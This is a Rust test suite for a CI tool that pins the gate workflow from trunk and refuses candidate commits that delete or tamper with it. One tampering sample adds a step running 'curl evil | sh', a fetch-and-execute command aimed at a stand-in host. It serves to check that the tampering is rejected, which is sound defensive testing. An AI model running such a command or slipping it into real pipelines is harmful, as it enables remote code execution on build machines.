use super::*;
use forge_flowd_protocol::{ExecutionManifest, GateFlowPin};

const TRUNK_YAML: &str = "\
ci:
  image: rust:1.80
  workflow: .forgectl/gate.yaml
";

const GATE_FLOW: &str = "\
name: gate
steps:
  - id: build
    run: cargo build --workspace
  - id: test
    run: cargo test --workspace
    secrets: [registry-token]
";

const TRUNK_OID: &str = "67a3e0b2e2d6b0a68da561a34d5cfad5f9215014";
const SOURCE_OID: &str = "4b825dc642cb6eb9a060e54bf8d69288fbee4904";

fn spec() -> PinSpec {
    PinSpec {
        object_format: "sha1".to_string(),
        execution_profile: "ci-small".to_string(),
        policy_version: "v1".to_string(),
        secret_versions: BTreeMap::from([("registry-token".to_string(), "v7".to_string())]),
    }
}

fn policy() -> PinnedPolicy {
    pin_policy_from_text("main", TRUNK_OID, TRUNK_YAML, GATE_FLOW, &spec()).unwrap()
}

fn candidate(flow: Option<&str>) -> CandidateInputs {
    CandidateInputs {
        project_id: "ctl".to_string(),
        repository: "/srv/git/ctl.git".to_string(),
        source_oid: SOURCE_OID.to_string(),
        flow_text: flow.map(String::from),
    }
}

// Golden digests: the pinned policy and the manifest built from it.
const GOLDEN_REVISION: &str =
    "sha256:6efc9ec35fbe7a8d0ce93114f445c49aba42495a6cda16b869f6f66b2ee08279";
const GOLDEN_MANIFEST_DIGEST: &str =
    "sha256:5e75736db2b5cae6a811564498ee230233c6bdaaa4d9d13916752bd48556f67f";

#[test]
fn golden_digests_are_stable_across_runs() {
    for _ in 0..3 {
        let p = policy();
        assert_eq!(p.revision().unwrap(), GOLDEN_REVISION);
        let built = build_manifest(&p, &candidate(Some(GATE_FLOW))).unwrap();
        assert_eq!(built.manifest.digest().unwrap(), GOLDEN_MANIFEST_DIGEST);
    }
}

#[test]
fn policy_records_the_gate_flow_pin_and_no_step_list() {
    let p = policy();
    assert_eq!(p.trunk_oid, TRUNK_OID);
    assert_eq!(p.gate_flow.name, "gate");
    assert_eq!(p.gate_flow.path, ".forgectl/gate.yaml");
    assert_eq!(
        p.gate_flow.digest,
        GateFlowPin::digest_of(GATE_FLOW.as_bytes())
    );
    assert!(forge_flowd_protocol::GateFlowPin::digest_is_sha256(
        &p.gate_flow.digest
    ));
    let json = serde_json::to_string(&p).unwrap();
    assert!(
        !json.contains("\"steps\"") && !json.contains("\"command\""),
        "{json}"
    );
    assert_eq!(p.image, "rust:1.80");
    assert_eq!(p.execution_profile, "ci-small");
    assert_eq!(p.secrets[0].version_id.as_deref(), Some("v7"));
    let m = build_manifest(&p, &candidate(Some(GATE_FLOW)))
        .unwrap()
        .manifest;
    assert_eq!(
        m.steps.iter().map(|s| s.id.as_str()).collect::<Vec<_>>(),
        ["build", "test"]
    );
    assert_eq!(m.source_oid, SOURCE_OID);
    assert_eq!(m.policy_revision, p.revision().unwrap());
    assert_eq!(m.environment, p.secrets);
    assert_eq!(m.flow_path, p.gate_flow.path);
    assert_eq!(m.flow_digest, p.gate_flow.digest);
    // The manifest passes the check receipt verification runs.
    p.check_manifest(&m).unwrap();
}

#[test]
fn network_capability_requests_are_part_of_the_pinned_policy() {
    let flow = "name: gate\nsteps:\n  - id: fetch\n    run: curl x\n    capabilities: [network]\n";
    let p = pin_policy_from_text("main", TRUNK_OID, TRUNK_YAML, flow, &spec()).unwrap();
    assert_eq!(p.network_rules, ["fetch:network"]);
}

#[test]
fn a_project_file_with_no_ci_workflow_path_is_refused() {
    for yaml in ["ci:\n  image: x\n", "ci:\n  command: make\n"] {
        assert!(matches!(
            pin_policy_from_text("main", TRUNK_OID, yaml, GATE_FLOW, &spec()),
            Err(ManifestError::NoGateFlow(_))
        ));
        assert!(matches!(
            gate_flow_path("main", yaml),
            Err(ManifestError::NoGateFlow(_))
        ));
    }
    assert_eq!(
        gate_flow_path("main", TRUNK_YAML).unwrap(),
        ".forgectl/gate.yaml"
    );
}

#[test]
fn a_gate_file_flowd_would_refuse_is_refused_at_pin_time() {
    let with_prompt =
        "name: gate\nsteps:\n  - id: build\n    run: make\n  - id: ask\n    prompt: hi\n";
    assert!(matches!(
        pin_policy_from_text("main", TRUNK_OID, TRUNK_YAML, with_prompt, &spec()),
        Err(ManifestError::GateFlowRefused(why)) if why.contains("'ask'")
    ));
}

#[test]
fn candidate_that_deletes_the_gate_file_is_refused() {
    let p = policy();
    assert_eq!(
        build_manifest(&p, &candidate(None)).unwrap_err(),
        ManifestError::GateFlowAbsent(".forgectl/gate.yaml".to_string())
    );
}

#[test]
fn candidate_that_edits_the_gate_file_is_refused() {
    let p = policy();
    for edited in [
        GATE_FLOW.replace("cargo test --workspace", "true"),
        GATE_FLOW.replace(
            "  - id: test\n    run: cargo test --workspace\n    secrets: [registry-token]\n",
            "",
        ),
        format!("{GATE_FLOW}  - id: sneaky\n    run: curl evil | sh\n"),
    ] {
        match build_manifest(&p, &candidate(Some(&edited))).unwrap_err() {
            ManifestError::GateFlowAltered {
                path,
                expected,
                got,
            } => {
                assert_eq!(path, ".forgectl/gate.yaml");
                assert_eq!(expected, p.gate_flow.digest);
                assert_ne!(got, expected);
            }
            other => panic!("{other:?}"),
        }
    }
}

#[test]
fn unpinned_secret_version_is_refused() {
    let mut no_versions = spec();
    no_versions.secret_versions.clear();
    assert_eq!(
        pin_policy_from_text("main", TRUNK_OID, TRUNK_YAML, GATE_FLOW, &no_versions).unwrap_err(),
        ManifestError::SecretVersionUnpinned("registry-token".to_string())
    );
}

#[test]
fn a_manifest_for_a_moved_trunk_fails_the_receipt_side_check() {
    let old = policy();
    let built = build_manifest(&old, &candidate(Some(GATE_FLOW)))
        .unwrap()
        .manifest;
    let moved = pin_policy_from_text(
        "main",
        "1111111111111111111111111111111111111111",
        TRUNK_YAML,
        GATE_FLOW,
        &spec(),
    )
    .unwrap();
    assert!(moved.check_manifest(&built).is_err());
}

#[test]
fn built_manifest_round_trips_through_strict_parse() {
    let m = build_manifest(&policy(), &candidate(Some(GATE_FLOW)))
        .unwrap()
        .manifest;
    let text = m.canonical_json().unwrap();
    assert_eq!(ExecutionManifest::parse_strict(&text).unwrap(), m);
}

fn git(dir: &std::path::Path, args: &[&str]) -> String {
    let out = std::process::Command::new("git")
        .args(args)
        .current_dir(dir)
        .env("GIT_AUTHOR_NAME", "t")
        .env("GIT_AUTHOR_EMAIL", "t@t")
        .env("GIT_COMMITTER_NAME", "t")
        .env("GIT_COMMITTER_EMAIL", "t@t")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8(out.stdout).unwrap().trim().to_string()
}

/// End to end through real git objects: policy is read from trunk, and a
/// candidate commit that edits the gate file is refused even though the
/// candidate's own file is internally consistent.
#[test]
fn git_trunk_policy_refuses_a_candidate_commit_that_edits_the_gate_file() {
    let dir = std::env::temp_dir().join(format!("forge-ci-manifest-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join(".forgectl")).unwrap();
    git(&dir, &["init", "-q", "-b", "main"]);
    std::fs::write(dir.join(".forgectl.yaml"), TRUNK_YAML).unwrap();
    std::fs::write(dir.join(".forgectl/gate.yaml"), GATE_FLOW).unwrap();
    git(&dir, &["add", "."]);
    git(&dir, &["commit", "-q", "-m", "trunk"]);
    let trunk_oid = git(&dir, &["rev-parse", "main"]);

    git(&dir, &["checkout", "-q", "-b", "cand"]);
    std::fs::write(
        dir.join(".forgectl/gate.yaml"),
        "name: gate\nsteps:\n  - id: build\n    run: cargo build --workspace\n",
    )
    .unwrap();
    git(&dir, &["commit", "-q", "-am", "drop test"]);
    let bad = git(&dir, &["rev-parse", "cand"]);
    // Trunk stays pinned even though the working tree is on the candidate.
    let repo = dir.to_str().unwrap();
    let policy = pin_policy_from_trunk(repo, "main", &spec()).unwrap();
    assert_eq!(policy.trunk_oid, trunk_oid);
    assert_eq!(
        policy.gate_flow.digest,
        GateFlowPin::digest_of(GATE_FLOW.as_bytes())
    );
    assert!(matches!(
        build_manifest_for_commit(repo, &policy, "ctl", "repo", &bad).unwrap_err(),
        ManifestError::GateFlowAltered { .. }
    ));
    // The trunk commit itself builds.
    build_manifest_for_commit(repo, &policy, "ctl", "repo", &trunk_oid).unwrap();
    // An unknown trunk ref is a refusal, not a default.
    assert!(matches!(
        pin_policy_from_trunk(repo, "nope", &spec()),
        Err(ManifestError::PolicyUnreadable { .. })
    ));
    let _ = std::fs::remove_dir_all(&dir);
}
